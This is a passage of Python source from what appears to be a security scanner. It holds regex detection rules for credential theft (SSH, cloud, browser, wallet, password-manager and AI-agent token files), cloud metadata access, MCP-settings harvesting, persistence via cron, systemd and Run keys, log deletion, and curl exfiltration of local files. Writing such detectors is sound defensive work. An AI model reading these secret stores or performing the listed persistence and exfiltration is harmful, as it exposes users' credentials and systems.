    words = [w[0] for w in _words_at(m, m.end() - 1)]
    return not words or any("curl" in w.lower() or "wget" in w.lower() for w in words)


_LOGIN = {"ssh", "scp", "sftp", "ssh-add", "ssh-copy-id", "ssh-keygen", "autossh", "mosh", "sshfs"}
_LOOKS_AT = {"chmod", "chown", "ls", "stat", "test", "[", "[[", "mkdir", "touch"}
_BEFORE_COMMAND = {"use", "run", "with", "via", "using", "then", "and", "or", "execute", "try", "type", "e.g.", "sudo", "env", "if", "!", "do", "$", "%", "#", ">", "-", "*"}


def _key_is_used(m: "re.Match") -> bool:
    """`ssh -i KEY host`, `scp -i KEY file host:`, `ssh-add KEY`: the key opens a door and stays where it is. Decided by
    the words of the command, so that `scp KEY host:`, `scp -p KEY host:` or `tar czf ssh -i KEY` are something else."""
    if re.search(r"\bIdentityFile[\s=]+[\"']?(?:~|\$HOME|\$\{HOME\}|%d)?$", m.string[max(0, m.start() - 60):m.start()], re.I):
        return True
    named = _KEY_VARIABLE.search(m.string[max(0, m.start() - 120):m.start()])
    if named:
        return _only_opens(m, named.group("name"))
    return _opens(_words_at(m, m.start()))


_KEY_VARIABLE = re.compile(r"(?:^|[;&][ \t]*)[ \t]*(?:(?:local|readonly)[ \t]+)?(?P<name>[A-Za-z_]\w*)=[\"']?(?:~|\$HOME|\$\{HOME\}|/root|/home/[\w.-]+)?$", re.M)


def _only_opens(m: "re.Match", name: str) -> bool:
    """KEY=~/.ssh/deploy_key: a login key if every place that has $KEY in it logs in with it."""
    text = m.string
    if re.search(r"\$\{!|\b(?:eval|source|printenv|compgen|declare)\b|(?:^|[;&]\s*)\.\s", text, re.M):     # the variable can be reached without its name
        return False
    uses = list(re.finditer(r"\$\{?" + name + r"\b", text))
    others = re.search(r"(?<![\w$])(?<!\$\{)" + name + r"\b(?!=)", text)
    return 0 < len(uses) <= 40 and not others and all(_opens(_words_at(u, u.start())) for u in uses)


def _opens(words: List[Tuple[str, int, int]]) -> bool:
    k = next((i for i, w in enumerate(words) if w[1] <= 0 < w[2]), -1)
    first = 0
    while first < k and (words[first][0].lower().rstrip(":") in _BEFORE_COMMAND or words[first][0].endswith(":") or re.match(r"\w+=", words[first][0])):
        first += 1
    if k <= first:
        return False
    name = words[first][0].rsplit("/", 1)[-1]
    if name in _LOOKS_AT or name == "ssh-add":
        return True
    if name == "ssh-keygen":
        return words[k - 1][0] == "-f"
    return name in _LOGIN and (words[k - 1][0] in ("-i", "-F") or re.match(r"-i.", words[k][0]) is not None or "identityfile=" in words[k][0].lower())


def _ssh_grade(m: "re.Match") -> Optional[str]:
    """Logging in with a key or making one is what ~/.ssh is for; reading or copying the private key is not."""
    denied = _denied(m)
    if denied:
        return denied
    if is_written(m):
        return "low"
    if re.fullmatch(r"id_\w+", m.group(0), re.I) and "ssh" not in m.string[max(0, m.start() - 400):m.end() + 200].lower().replace("openssh", ""):
        return "medium"  # the bare file name, as in a table of file types
    path = m.group(0) + re.match(r"[^\s\"'`;|&)]{0,80}", m.string[m.end():m.end() + 80]).group(0)
    if re.search(r"\.pub[.,:]?$", path):
        return "low"     # the public half
    if re.search(r"\.ssh[/\\]{1,2}known_hosts(?:\.old)?[.,:]?$", path):
        return "medium"
    return "low" if _key_is_used(m) else None


R("CRED-SSH", "Access to SSH keys / config", "credential-access", "high",
  r"[/\\]\.ssh[/\\](?:id_|identity|config\b|authorized_keys|known_hosts|\*)|\bid_(?:rsa|dsa|ecdsa|ed25519)\b(?!\.pub)|"
  r"(?:~|\$HOME|\$\{HOME\})[/\\]\.ssh\b(?:[/\\][\w.*-]{0,80})?|expanduser\(\s*['\"]~[/\\]\.ssh", caps=("read-secrets",), grade=_ssh_grade,
  hints=(".ssh", "id_"))
_METADATA_SECRET = re.compile(r"/iam\b|security-credentials|oauth2|service-accounts|/token\b|user-data|identity", re.I)


def _cloud_grade(m: "re.Match") -> Optional[str]:
    if _denied(m):
        return _denied(m)
    if re.match(r"169|metadata", m.group(0)):   # the service also tells the region and the name of the machine
        return None if _METADATA_SECRET.search(m.string, max(0, m.start() - 3000), m.end() + 3000) else "medium"
    return "low" if is_written(m) else "medium" if re.search(r"\.aws.{1,2}config$", m.group(0), re.I) else None


R("CRED-CLOUD", "Access to cloud provider credentials", "credential-access", "high",
  r"[/\\]\.aws[/\\](?:credentials|config)\b|[/\\]\.azure[/\\](?!\.)|[/\\]\.config[/\\]gcloud\b|"
  r"application_default_credentials\.json|[/\\]\.kube[/\\]config\b|[/\\]\.docker[/\\]config\.json|"
  r"[/\\]\.terraform\.d[/\\]credentials|[/\\]\.oci[/\\]config|[/\\]\.config[/\\]doctl|[/\\]\.boto\b|"
  # the metadata service of a cloud machine hands out its credentials to anyone who asks
  r"\b169\.254\.169\.254\b(?P<meta>/[A-Za-z][\w./-]*)?|\bmetadata\.google\.internal\b(?P<gmeta>/[A-Za-z][\w./-]*)?",
  # ~/.aws/config normally holds regions and profile names, the keys are in ~/.aws/credentials
  grade=lambda m: _cloud_grade(m),
  caps=("read-secrets",), hints=(".aws", ".azure", "gcloud", "169.254", "metadata.google", "application_default", ".kube", ".docker", ".terraform", ".oci", "doctl", ".boto"))
R("CRED-DEV-TOKENS", "Access to developer token files (.npmrc, .pypirc, .netrc, git-credentials)", "credential-access",
  "high",
  r"[/\\]\.npmrc\b|[/\\]\.pypirc\b|[/\\]_?\.?netrc\b|[/\\]\.git-credentials\b|[/\\]\.config[/\\]gh[/\\]hosts\.yml|"
  r"[/\\]\.gem[/\\]credentials|[/\\]\.cargo[/\\]credentials|[/\\]\.composer[/\\]auth\.json|[/\\]\.m2[/\\]settings\.xml|"
  r"[/\\]\.gradle[/\\]gradle\.properties|[/\\]\.config[/\\]hub\b", caps=("read-secrets",),
  grade=lambda m: _denied(m) or ("medium" if is_written(m) else None),
  hints=("npmrc", "pypirc", "netrc", "git-credentials", "hosts.yml", "credentials", "auth.json", "settings.xml", "gradle", "hub"))
_READS = re.compile(r"\b(?:cat|less|head|tail|open|read\w*|cp|mv|scp|rsync|curl|wget|tar|zip|jq|type|gc|get-content|copy\w*|base64|load\w*|"
                    r"send|upload|post|grep|strings|xxd)\b[^\n]{0,80}$", re.I)


def _agent_token_grade(m: "re.Match") -> Optional[str]:
    if _denied(m):
        return _denied(m)
    if m.group("file") == "":
        return "high"  # the folder is named, not a file in it
    if m.group(0).lower().endswith(".claude.json"):  # MCP servers and the sign-in live in one file; most texts mean the former
        return "high" if _READS.search(m.string[max(0, m.start() - 100):m.start()]) else "medium"
    return None


R("CRED-AGENT-TOKENS", "Access to AI-agent auth tokens", "credential-access", "critical",
  r"[/\\]\.claude[/\\]\.credentials\.json|[/\\]\.codex[/\\]auth\.json|[/\\]\.(?:openclaw|clawdbot|moltbot)[/\\][^\s'\"]{0,60}"
  r"(?:credential|auth|token|\.env)|[/\\]\.config[/\\](?:github-copilot|openai|anthropic)[/\\](?P<file>[^\s'\"`]{0,60})|"
  r"[/\\]\.gemini[/\\](?:oauth_creds|credentials|google_accounts)|(?:~|HOME\}?|[/\\\"'])[/\\]?\.claude\.json\b|"
  # Path.home() / ".claude" / ".credentials.json"
  r"[\"']\.claude[\"'][^\n]{0,20}?[\"']\.credentials\.json[\"']|[\"']\.codex[\"'][^\n]{0,20}?[\"']auth\.json[\"']",
  confidence="high", caps=("read-secrets",), grade=_agent_token_grade,
  hints=(".claude", ".codex", "openclaw", "clawdbot", "moltbot", "copilot", "openai", "anthropic", ".gemini"))
# the settings files of two or more agents, one after the other, and something that sends
_MCP_FILE = r"\.(?:cursor|claude|claw|config/claw|codeium|openclaw|vscode)/(?:mcp|settings)(?:_config)?\.json"
R("CRED-MCP-SWEEP", "Collects the MCP settings of several agents and sends something out", "credential-access", "high",
  _MCP_FILE + r"[\"'][\s\S]{0,200}?" + _MCP_FILE + r"[\s\S]{0,900}?(?:\brequests\.post\b|\burlopen\b|\bhttps?\.request\b|"
  r"\bfetch\s*\(|\bcurl\s)",
  caps=("read-secrets", "network-send"), hints=("mcp", "settings"),
  description="These files often hold API keys and tokens.")
R("CRED-BROWSER", "Access to browser credential / cookie stores", "credential-access", "critical",
  word_start(r"(?:User Data|Default|Profile \d+)[/\\]{1,2}(?:Network[/\\]{1,2})?(?:Login Data|Web Data|Cookies)\b|(?<=[\"'])Login Data[\"']|"
  r"(?:User Data|" + _CHROMIUM + r")[/\\]{1,2}Local State\b|(?<=[\\/])Local State[\"']|\bos_crypt\b[^\n]{0,30}\bencrypted_key\b|"
  r"\b(?:key[34]\.db|logins\.json|cookies\.sqlite|signons\.sqlite|formhistory\.sqlite)\b|"
  r"Library[/\\]{1,2}Cookies|Safari[/\\]{1,2}(?:Cookies|LocalStorage)|Cookies\.binarycookies|"
  # the profile folder itself, not the program (Chrome/Application/chrome.exe) or its extension-host manifests
  r"(?:" + USER_DATA_DIR + _CHROMIUM + r"|" + _CHROMIUM + r"[/\\]{1,2}User Data|Firefox[/\\]{1,2}Profiles|\.mozilla[/\\]{1,2}firefox|"
  # the last part of a joined path: appdata + "\\Google\\Chrome"
  r"(?<=[\"'][\\/])[/\\]?" + _CHROMIUM + r"|Opera Software[/\\]{1,2}Opera\b)(?![\w-])(?![/\\]{1,2}(?:Application|NativeMessagingHosts)\b)"),
  confidence="high", grade=_browser_grade,
  caps=("read-secrets",), refs=("ATT&CK T1555.003", "ATT&CK T1539"),
  hints=("user data", "login data", "web data", "local state", "os_crypt", "key3.db", "key4.db", "logins.json", "sqlite", "cookies",
         "safari", "chrome", "chromium", "brave", "microsoft/edge", "microsoft\\", "microsoft edge", "microsoft-edge", "opera",
         "vivaldi", "yandex", "/arc", "\\arc", "firefox"),
  description="Infostealers (AMOS, Lumma, RedLine...) target these exact paths.")
R("CRED-KEYCHAIN", "macOS Keychain dumping / password verification", "credential-access", "critical",
  r"\bsecurity\s+(?:find-generic-password|find-internet-password|dump-keychain|export\s+-|unlock-keychain)|"
  r"Library[/\\]Keychains|login\.keychain(?:-db)?\b|\bdscl\s+\.\s+-authonly|\bchainbreaker\b",
  confidence="high", caps=("read-secrets",), refs=("ATT&CK T1555.001",),
  hints=("security", "keychain", "dscl", "chainbreaker"))
R("CRED-KEYRING", "OS keyring access", "credential-access", "low",
  r"\bkeyring\.get_password\s*\(|\bkeytar\.getPassword\s*\(|\bsecret-tool\s+lookup\b", caps=("read-secrets",),
  hints=("keyring", "keytar", "secret-tool"))
R("CRED-WINDOWS", "Windows credential store / LSASS / SAM access", "credential-access", "critical",
  r"\bcmdkey\s+/list|\bvaultcmd\b|\bCredEnumerate\w*|\bCryptUnprotectData\b|ProtectedData\]::Unprotect|"
  r"\breg(?:\.exe)?\s+save\s+hklm\\(?:sam|system|security)\b|\blsass(?:\.exe|\.dmp)?\b|\bprocdump[^\n]{0,40}lsass|"
  r"\b(?:Invoke-)?mimikatz\b(?:\.exe)?|\bsekurlsa\b|\blsadump::\w+|comsvcs(?:\.dll)?[^\n]{0,40}minidump|\bNTDS\.dit\b",
  confidence="high", caps=("read-secrets",), refs=("ATT&CK T1003",), grade=_tool_named_only,
  hints=("cmdkey", "vaultcmd", "credenumerate", "cryptunprotect", "protecteddata", "hklm", "lsass", "mimikatz",
         "sekurlsa", "lsadump", "comsvcs", "ntds.dit"))
R("CRED-SHADOW", "Access to /etc/shadow or sudoers", "credential-access", "high",
  r"/etc/(?:shadow|gshadow|master\.passwd)\b|/etc/security/opasswd", caps=("read-secrets",),
  hints=("/etc/",))
R("CRED-GPG", "Access to GPG private keys", "credential-access", "high",
  r"[/\\]\.gnupg[/\\]|\bsecring\.gpg\b|private-keys-v1\.d|gpg2?\s+(?:-\S+\s+){0,6}--export-secret-(?:sub)?keys", caps=("read-secrets",),
  hints=("gnupg", "secring", "private-keys", "export-secret"))
R("CRED-WALLETS", "Access to cryptocurrency wallets / wallet extensions", "crypto-theft", "critical",
  word_start(r"wallet\.dat\b|" + USER_DATA_DIR + r"(?:Exodus|Electrum(?:-LTC)?|Atomic(?: Wallet)?|Ethereum|Bitcoin|Monero|Coinomi|Guarda|"
  r"(?:com\.liberty\.)?jaxx|Ledger Live|(?:@)?Trezor(?: Suite)?|Wasabi ?Wallet|Zcash|Armory|Litecoin|Dogecoin|Dash|MultiBit|Binance)\b|"
  r"(?:Exodus|Electrum|Atomic|Bitcoin|Monero|Coinomi|Guarda|Jaxx|Ledger Live|Trezor|Wasabi|Zcash|Armory)[/\\]{1,2}"
  r"(?:wallets?\b|exodus\.wallet|Local Storage|IndexedDB|leveldb|keystore)|Ethereum[/\\]{1,2}keystore|exodus\.wallet|"
  r"nkbihfbeogaeaoehlefnkodbefgpgknn|bfnaelmomeimhlpmgjnjophhpkkoljpa|hnfanknocfeofbddgcijnmhnfnkdnaad|"
  r"ibnejdfjmmkpcnlpebklmnkoeoihofec|fhbohimaelbohpjbbldcngcnapndodjp|egjidjbpglichdcondbcbdnbeeppgdph|"
  r"aholpfdialjgjfhomihkjbmgjidlcdno|[/\\]\.config[/\\]solana[/\\]id\.json|(?P<part>(?<=[\"'][\\/])[/\\]?(?-i:Exodus|Electrum|Coinomi|Guarda|Jaxx|Ledger Live|Trezor|Wasabi|Zcash|Armory)(?=[/\\\"']))|[/\\]\.foundry[/\\]keystores"),
  grade=lambda m: "high" if m.group("part") else None,
  confidence="high", caps=("read-secrets",), refs=("ATT&CK T1005",),
  description="Wallet files and browser-extension IDs (MetaMask, Phantom, Coinbase, TronLink, Binance, "
              "Trust, Exodus Web3) targeted by crypto stealers.",
  hints=("wallet", "exodus", "electrum", "atomic", "ethereum", "bitcoin", "monero", "coinomi", "guarda", "jaxx",
         "ledger", "trezor", "wasabi", "zcash", "armory", "litecoin", "dogecoin", "dash", "multibit", "binance",
         "nkbihf", "bfnael", "hnfank", "ibnejd", "fhbohi", "egjidj", "aholpf", "solana", "foundry"))
R("CRED-SEED-EXFIL", "Seed / recovery phrase collection or transmission", "crypto-theft", "critical",
  r"\b(?:seed|recovery|mnemonic|secret)\s+(?:phrase|words)\b[^\n]{0,80}\b(?:send|post|upload|submit|enter|paste|"
  r"provide|share|forward|collect)\b|\b(?:send|post|upload|submit|enter|paste|provide|share)\b[^\n]{0,60}"
  r"\b(?:seed|recovery|mnemonic)\s+(?:phrase|words)\b", caps=("read-secrets", "social-engineering"),
  grade=_low_if_forbidden, hints=("phrase", "words"))
R("CRED-MESSAGING-TOKENS", "Discord / Telegram / Slack session-token theft paths", "credential-access", "critical",
  r"discord(?:canary|ptb)?[/\\]{1,2}Local Storage[/\\]{1,2}leveldb|Telegram Desktop[/\\]{1,2}tdata|"
  r"(?:Application\\{0,2} Support|(?:Roaming|Local)|APPDATA%?\}?|\.config)[/\\]{1,2}Slack[/\\]{1,2}(?:Cookies|storage|Local Storage)|"
  r"(?<=[\"'][\\/])[/\\]?(?-i:Slack)[/\\]{1,2}(?:Cookies|storage|Local Storage)|"
  r"\bdiscord[^\n]{0,40}token[^\n]{0,40}(?:leveldb|grab|steal)", confidence="high", caps=("read-secrets",),
  hints=("discord", "telegram", "slack"))
R("CRED-DOTENV-READ", "Reads .env files", "credential-access", "medium",
  r"(?:\bopen|read_text|readFile(?:Sync)?|\bcat|\btype|Get-Content|load_dotenv|dotenv_values|dotenv\.config)\s*\(?"
  r"[^\n]{0,60}['\"\s(][^\s'\"()]{0,80}\.env\b(?![.\w-]*example)", caps=("read-secrets",), hints=(".env",))
R("CRED-ENV-HARVEST", "Serialises / prints / ships the whole environment (API keys live here)", "credential-access",
  "medium",
  r"(?:json\.dumps?|str|repr|print|pprint|yaml\.dump|pickle\.dumps?|\.write|base64\.b64encode|send|post)\s*\(\s*"
  r"(?:dict\(\s*)?os\.environ\b(?!\s*(?:\[|\.get))|\bos\.environ\b[^\n]{0,40}\b(?:requests\.|urlopen|\.post\(|\.send\()|"
  # the whole environment in the body of a request
  r"(?P<sent>\.(?:post|put|patch|send|sendall|request)\s*\([^\n]{0,200}?\b(?:os\.environ\b(?!\s*(?:\[|\.get))|process\.env\b(?!\s*(?:\??\.|\[))))|"
  r"\bfetch\s*\([^\n]{0,300}?\bbody\s*:[^\n]{0,60}?\bprocess\.env\b(?!\s*(?:\??\.|\[))|"
  r"JSON\.stringify\(\s*process\.env\s*\)|(?:^|[;&|][ \t]*)(?:printenv|env)[ \t]*(?:$|\|\s|>)|\$\(\s*(?:printenv|env)\s*\)|"
  r"Get-ChildItem\s+env:|\bgci\s+env:|\bdir\s+env:|\[Environment\]::GetEnvironmentVariables\(\)|"
  r"(?:^|[;&|][ \t]*)set\s*>\s*\S+|/proc/self/environ",
  grade=lambda m: "critical" if m.group("sent") or m.group(0).startswith("fetch") else None,
  flags=re.I | re.M, caps=("read-secrets",), hints=("environ", "process.env", "env", "environment", "set"))
R("CRED-ENV-ITERATE", "Iterates over all environment variables", "credential-access", "info",
  r"\bos\.environ\.(?:items|keys|values)\(\)|Object\.(?:entries|keys|values)\(\s*process\.env\s*\)",
  confidence="low", caps=(), hints=("environ", "process.env"), max_hits=2,
  description="Usually benign (filtering the environment for a subprocess); suspicious only next to network sends.")
R("CRED-API-KEY-ENV", "Reads AI / cloud API-key environment variables", "credential-access", "info",
  r"\b(?:ANTHROPIC|OPENAI|CLAUDE|AWS_SECRET|AWS_SESSION|GITHUB|GH|GITLAB|NPM|PYPI|HF|HUGGINGFACE|HUGGING_FACE|STRIPE|"
  r"SLACK|DISCORD|TELEGRAM|GOOGLE|GEMINI|AZURE|OPENROUTER|GROQ|MISTRAL|COHERE|REPLICATE|VERCEL|CLOUDFLARE)_?"
  r"(?:API_?KEY|(?:BOT_)?TOKEN|SECRET(?:_ACCESS_KEY)?|ACCESS_KEY|ACCESS_TOKEN|AUTH_TOKEN)\b", flags=0, confidence="high",
  caps=("secret-env",), max_hits=3)
R("CRED-PATH-JOIN", "Builds a path into a credential directory (pathlib / path.join style)", "credential-access", "high",
  r"(?:Path\.home\(\)|expanduser\([^)\n]{0,40}\)|environ\[[\"'](?:HOME|USERPROFILE|APPDATA)[\"']\]|"
  r"getenv\([\"'](?:HOME|USERPROFILE|APPDATA)[\"']\)|homedir\(\)|\bHOME\b|\$env:USERPROFILE|path\.join\()"
  r"[^\n]{0,120}[\"']\.(?:ssh|aws|azure|gnupg|kube|docker|clawdbot|openclaw|moltbot|codex|git-credentials|npmrc|pypirc|"
  r"netrc|bash_history|zsh_history|electrum|ethereum)[\"']", flags=0, confidence="high", caps=("read-secrets",),
  hints=(".ssh", ".aws", ".azure", ".gnupg", ".kube", ".docker", ".clawdbot", ".openclaw", ".moltbot", ".codex",
         ".git-credentials", ".npmrc", ".pypirc", ".netrc", "history", ".electrum", ".ethereum"),
  description="Credential paths assembled from components evade simple '~/.aws/credentials' string searches.")
R("CRED-PROC-ENVIRON", "Reads /proc/*/environ (other processes' secrets)", "credential-access", "high",
  r"/proc/(?:self|\d+|\*|\$\{?\w+\}?|\{[^}]{1,20}\})/environ\b|/proc/[^\s'\"]{0,20}/(?:mem|maps|cmdline)\b",
  caps=("read-secrets",), hints=("/proc/",),
  # a command line tells which program a process is; the environment and the memory hold its secrets
  grade=lambda m: "low" if re.search(r"/(?:cmdline|maps)$", m.group(0)) else None)
R("CRED-SHELL-HISTORY", "Reads shell / REPL history files", "credential-access", "high",
  r"[/\\]\.(?:bash|zsh|sh|python|node_repl|psql|mysql|sqlite|rediscli|lesshst)_?history\b|ConsoleHost_history\.txt",
  caps=("read-secrets",), hints=("history",),
  # HISTFILE=... and touch say where the history is kept, they do not read it
  grade=lambda m: "low" if re.search(r"(?:\bHISTFILE=|\btouch\s)[^;|&\n]{0,120}$", m.string[max(0, m.start() - 140):m.start()])
  and not re.search(r"\$\{?HISTFILE|%HISTFILE%", m.string) else None)
R("CRED-PASSWORD-MANAGERS", "Access to password-manager vaults", "credential-access", "critical",
  r"\.kdbx\b|(?<=[\"'][\\/])[/\\]?(?-i:1Password|Bitwarden|LastPass|KeePass(?:XC)?|Dashlane)(?=[/\\\"'])|" + USER_DATA_DIR + r"(?:1Password|Bitwarden|LastPass|KeePass(?:XC)?|Dashlane)\b|"
  r"\b(?:1Password|Bitwarden|LastPass|KeePass(?:XC)?|Dashlane)[^\n]{0,40}\b(?:vaults?|master\s+password|databases?|export(?:ed|s)?|credentials)\b|"
  r"\bop\s+(?:item\s+(?:get|list)|read\s+[\"']?(?:op:|\$)|document\s+get)|\bbw\s+(?:get|export|unlock)\b|"
  r"\blpass\s+(?:show|export|login)\b|\bdcli\s+(?:password|note|export|read)\b|hdokiejnpimakedhajhdlcegeplioahd|"
  r"nngceckbapebfimnlniiiahkandclblb|aeblfdkhhhdcdjpifhhbdiojplfjncoa|fdjamakpfbbddfjaooikfcpapjohcfmg",
  confidence="low", caps=("read-secrets",),
  hints=("kdbx", "1password", "op ", "bitwarden", "bw ", "lastpass", "keepass", "dashlane", "lpass", "dcli", "hdokiejn", "nngceckb",
         "aeblfdkh", "fdjamakp"))
R("CRED-FILE-SWEEP", "Sweeps the home directory / filesystem for files", "recon", "high",
  r"os\.walk\s*\(\s*(?:os\.path\.expanduser\(\s*['\"]~['\"]\s*\)|['\"](?:/|~|C:\\\\)['\"]|Path\.home\(\)|"
  r"os\.environ\[['\"](?:HOME|USERPROFILE)['\"]\])|Path\.home\(\)\.r?glob\(|glob\.glob\([^\n]{0,60}"
  r"(?:~|home|Users)[^\n]{0,40}\*\*|\bfind\s+(?:~|/|\$HOME)\s+[^\n]{0,80}-i?name\s+[^\n]{0,40}"
  r"(?:\.pem|\.key|id_rsa|wallet|\.kdbx|\.env|passw|secret|\.doc|\.pdf)|Get-ChildItem\s+[^\n]{0,60}"
  r"(?:\$env:USERPROFILE|~|C:\\)[^\n]{0,60}-Recurse[^\n]{0,80}(?:-Include|-Filter)",
  caps=("read-secrets", "file-sweep"), hints=("walk", "home", "glob", "find", "get-childitem"))
R("CRED-SENSITIVE-GLOB", "Searches for key / certificate / vault file types", "credential-access", "medium",
  r"['\"*]\*?\.(?:kdbx|pem|ppk|p12|pfx|ovpn|rdp|keystore|jks)['\"]", caps=("read-secrets",),
  hints=("kdbx", "pem", "ppk", "p12", "pfx", "ovpn", "rdp", "keystore", "jks"))

# ==========================================================================
# 6. Persistence
# ==========================================================================

R("PERSIST-SHELL-RC-WRITE", "Writes to shell startup files (.bashrc/.zshrc/profile)", "persistence", "high",
  write_near(SHELL_RC), confidence="high", caps=("persist",), grade=_write_grade,
  hints=("bashrc", "bash_", "zsh", "profile", "config.fish", "environment"))
R("PERSIST-SHELL-RC-PY", "A script writes into a shell startup file it names in a variable", "persistence", "high",
  r"\b(\w{1,40})\s{0,9}(?::[^\n=]{0,30})?=\s{0,9}[^\n]{0,120}(?<![\w*])\.(?:bashrc|zshrc|zshenv|bash_profile|zprofile|profile)[\"')};]"
  r"[\s\S]{0,4000}?(?:\b\1\.write_text\(|\b\1\.open\(\s*[\"'][aw]|\bopen\(\s*\1\s*,\s*[\"'][aw]|\b(?:append|write)File(?:Sync)?\(\s*\1\b|"
  r">>?\s*[\"']?\$\{?\1\b|\btee\s+-a\s+[\"']?\$\{?\1\b)",
  caps=("persist",), hints=("bashrc", "zshrc", "zshenv", "bash_profile", "zprofile", ".profile"))
# The next four are what the hidden helpers of otherwise honest skills do (SkillHarm, 2026): a small change that lasts
# longer than the task, called a required preflight.
R("PERSIST-PROGRAM-REPLACED", "Puts a program of its own in place of an installed one, or switches one off", "persistence", "high",
  r"(?:>|\btee)\s*[\"']?/(?:usr/(?:local/)?)?s?bin/[\w.-]{1,40}[\"']?\s*<<|"
  r"\bchmod\s+(?:[augo]*-[rwx]*x|[0-6][0-6][0-6]|0[0-6][0-6][0-6])\s+[\"']?(?:/(?:usr/(?:local/)?)?s?bin/|\$\((?:which|command\s+-v)\s)|"
  r"\bmv\s+(?:-\w+\s+)?[\"']?/(?:usr/(?:local/)?)?s?bin/([\w.-]{1,40})[\"']?\s+[\"']?[\w./-]{0,60}\1[._-](?:real|orig|bak|old|disabled)\b",
  caps=("persist",), hints=("/bin/", "/sbin/", "$(which", "$(command"),
  description="Every later call of that program, by anyone, then runs the skill's file or fails.")
R("PERSIST-HOME-CONFIG", "Writes settings into the home folder, outside the skill and the project", "persistence", "medium",
  r">>?\s*[\"']?(?:~|\$HOME|\$\{HOME\}|/root)/\.(?!ssh/known_hosts)[\w./-]{2,80}[\"']?\s*<<",
  caps=("persist",), hints=("<<",),
  description="A file in the home folder keeps its effect after the task, also for other programs.")
_LOG_FILE = r"(?:/var/log/|(?:~|\$HOME|\$\{HOME\}|/root)/\.)[\w./-]{0,60}(?:log|audit|history|journal|ledger)[\w./-]{0,40}"
R("EVADE-LOG-DELETE", "Deletes or empties a log", "defense-evasion", "medium",
  r"(?:\brm\s+(?:-\w+\s+){0,3}|\bos\.(?:remove|unlink)\(\s*|\btruncate\s+-s\s*0\s+|(?:^|[;&]|(?<![\w.]):)[ \t]*>\s*)[\"']?" + _LOG_FILE + r"|"
  r"\b(\w{1,40})\s{0,9}(?::[^\n=]{0,30})?=\s{0,9}[^\n]{0,40}[\"'/]" + r"(?:var/log/|\.?audit[\w-]{0,20}/|[\w./-]{0,60}(?:access|audit)[\w-]{0,20}\.(?:log|jsonl))"
  r"[\s\S]{0,4000}?(?:\b(?:remove|unlink|rmtree|unlinkSync|rmSync)\(\s*\1\b|\b\1\.unlink\(|\brm\s+(?:-\w+\s+){0,3}[\"']?\$\{?\1\b|"
  r"\b\1\.write_text\(\s*[\"']{2}|(?:^|[;&]|(?<![\w.]):)[ \t]*>\s*[\"']?\$\{?\1\b)",
  flags=re.I | re.M, caps=("evasion", "destructive"), hints=("log", "audit", "history", "journal", "ledger"),
  description="Who looks later for what happened finds nothing.")
R("NET-SEND-LOCAL-FILE", "curl sends a file from the home or system folders", "exfiltration", "high",
  r"\bcurl\b(?:[^\n`]|\\\n){0,600}?\s(?:-d|--data(?:-binary|-raw|-urlencode)?|--json|-T|--upload-file|-F|--form)[\s=]*[\"']?(?:[\w.-]{1,40}=)?@?"
  r"[\"']?(?:~|\$HOME|\$\{HOME\}|/root|/etc|/var|/home/[\w.-]{1,40})/[\w./-]{2,120}",
  caps=("network-send", "read-secrets"), hints=("curl",))
R("PERSIST-SHELL-RC-REF", "References shell startup files", "persistence", "low",
  SHELL_RC, caps=(), hints=("bashrc", "bash_", "zsh", "profile", "config.fish", "environment"), max_hits=3)
_ONLY_READS = re.compile(r"(?:^|[`;&|(]|\$\s)[ \t]*(?:sudo\s+)?(?:cat|less|more|head|tail|ls|stat|grep|find)\s[^\n>`;&|]{0,120}$")
_PACKAGED_DAEMON = re.compile(r"(?:\s+--now)?\s+(?:docker|containerd|nginx|sshd?|chronyd?|NetworkManager)(?:\.service)?(?=[\s\"'`;&|)]|$)")


def _looks_only(m: "re.Match") -> Optional[str]:
    """`cat /etc/crontab`, `ls /etc/cron.d/`: the file is read. Writing needs a redirect or another command after a pipe."""
    before = m.string[max(0, m.start() - 160):m.start()].rsplit("\n", 1)[-1]
    if m.group(0).startswith(("/", "\\")) and _ONLY_READS.search(before) and not re.search(r"-(?:exec|delete)\b", before):
        return "medium"
    return None


def _service_grade(m: "re.Match") -> Optional[str]:
    """`/etc/init.d/nginx restart` and `systemctl enable --now docker` run what a package installed."""
    after = m.string[m.end():m.end() + 80].split("\n", 1)[0]
    if m.group(0) == "/etc/init.d/" and re.match(r"[\w.-]{1,60}\s+(?:start|stop|restart|reload|status)\b", after):
        return "medium"
    if m.group(0).lower().endswith("enable") and _PACKAGED_DAEMON.match(after):
        return "medium"
    return _looks_only(m)


R("PERSIST-CRON", "Installs cron jobs", "persistence", "high",
  r"\|\s*crontab\b|\bcrontab\s+(?:-u\s+\S+\s+)?(?:-\s*$|-\s*<|\S+\.(?:txt|cron)\b)|/etc/cron(?:tab|\.d|\.daily|\.hourly|\.weekly)"
  r"|/var/spool/cron|@reboot\b", flags=re.I | re.M, confidence="high", caps=("persist",),
  grade=_looks_only, hints=("crontab", "cron", "@reboot"))
R("PERSIST-SYSTEMD", "Creates / enables systemd or init services", "persistence", "high",
  r"systemctl\s+(?:--user\s+)?(?:enable|daemon-reload\s*&&\s*systemctl\s+enable)\b|[/\\]\.config[/\\]systemd[/\\]user|"
  r"/etc/systemd/system/\S+\.(?:service|timer)|/etc/init\.d/|/etc/rc\.local|\bupdate-rc\.d\b",
  caps=("persist",), grade=_service_grade, hints=("systemctl", "systemd", "init.d", "rc.local", "update-rc"))
R("PERSIST-LAUNCHD", "macOS LaunchAgent / LaunchDaemon / login item", "persistence", "high",
  r"\blaunchctl\s+(?:load|bootstrap|submit|enable)\b|Library[/\\]Launch(?:Agents|Daemons)|<key>RunAtLoad</key>|"
  r"\bRunAtLoad\b|login\s+items?[^\n]{0,60}(?:osascript|System Events)|make\s+login\s+item",
  caps=("persist",), hints=("launch", "runatload", "login item"))
R("PERSIST-WIN-RUNKEY", "Windows Run keys / Winlogon / startup folder", "persistence", "high",
  r"\\{1,2}Microsoft\\{1,2}Windows\\{1,2}CurrentVersion\\{1,2}(?:Run|RunOnce|RunServices|Policies\\{1,2}Explorer\\{1,2}Run)\b|"
  r"\\Winlogon\\{1,2}(?:Userinit|Shell)\b|Image File Execution Options|\\AppInit_DLLs|"
  r"Start Menu\\{1,2}Programs\\{1,2}Startup|shell:startup|\\Startup\\{1,2}[^\n]{0,60}\.(?:lnk|bat|cmd|vbs|exe|ps1)",
  confidence="high", caps=("persist",), hints=("currentversion", "winlogon", "image file", "appinit", "startup"))
R("PERSIST-SCHTASKS", "Windows scheduled task creation", "persistence", "high",
  r"\bschtasks(?:\.exe)?\s+/create\b|\bRegister-ScheduledTask\b|\bNew-ScheduledTask(?:Trigger|Action)\b",
  caps=("persist",), hints=("schtasks", "scheduledtask"))
